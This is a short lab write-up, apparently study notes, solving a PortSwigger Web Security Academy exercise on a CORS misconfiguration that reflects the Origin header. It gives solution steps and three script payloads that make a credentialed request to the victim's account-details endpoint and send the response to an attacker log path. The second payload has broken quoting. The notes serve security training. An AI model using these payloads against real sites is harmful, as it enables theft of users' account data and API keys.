<details>
<summary>

### Apprentice [lab](https://portswigger.net/web-security/cors/lab-basic-origin-reflection-attack):<br>CORS vulnerability with basic origin reflection

</summary>

- Solution

    1. login in as wiener peter and look at the responses headers
    2. `Access-Control-Allow-Credentials` header may indicate CORS support. Use `Origin` header and set it to a random website.
    3. `Access-Control-Allow-Origin` is reflected in the response.
    4. HTML payloads:

        1. Portswigger's payload
            ```html
            <script>
                var req = new XMLHttpRequest();
                req.onload = reqListener;
                req.open('get','YOUR-LAB-ID.web-security-academy.net/accountDetails',true);
                req.withCredentials = true;
                req.send();

                function reqListener() {
                    location='/log?key='+this.responseText;
                };
            </script>
            ```

        2. Popo hack's payload
            ```html
            <script>
                const request = new XMLHttpRequest()

                request.open("get", "https://uuid.web-security-academy.net/accountDetails, true)

                request.onload = ()=>{
                    window.location.href = '/popo?key=" + request.responseText
                }

                request.withCredentials = true
                request.send()
            </script>
            ```

        3. Rana Khalil's payload
            ```html
            <script>
                var xhr = new XMLHttpRequest();
                var url = "https://uuid.web-security-academy.net"

                xhr.onreadystatechange = function() {
                    if (xhr.readyState == XMLHttpRequest.DONE){
                        fetch("/log?key=" + xhr.responseText)
                    }
                }

                xhr.open('GET', url + "/accountDetails", true);
                xhr.withCredentials = true;
                xhr.send(null)
            </script>
            ```

</details>
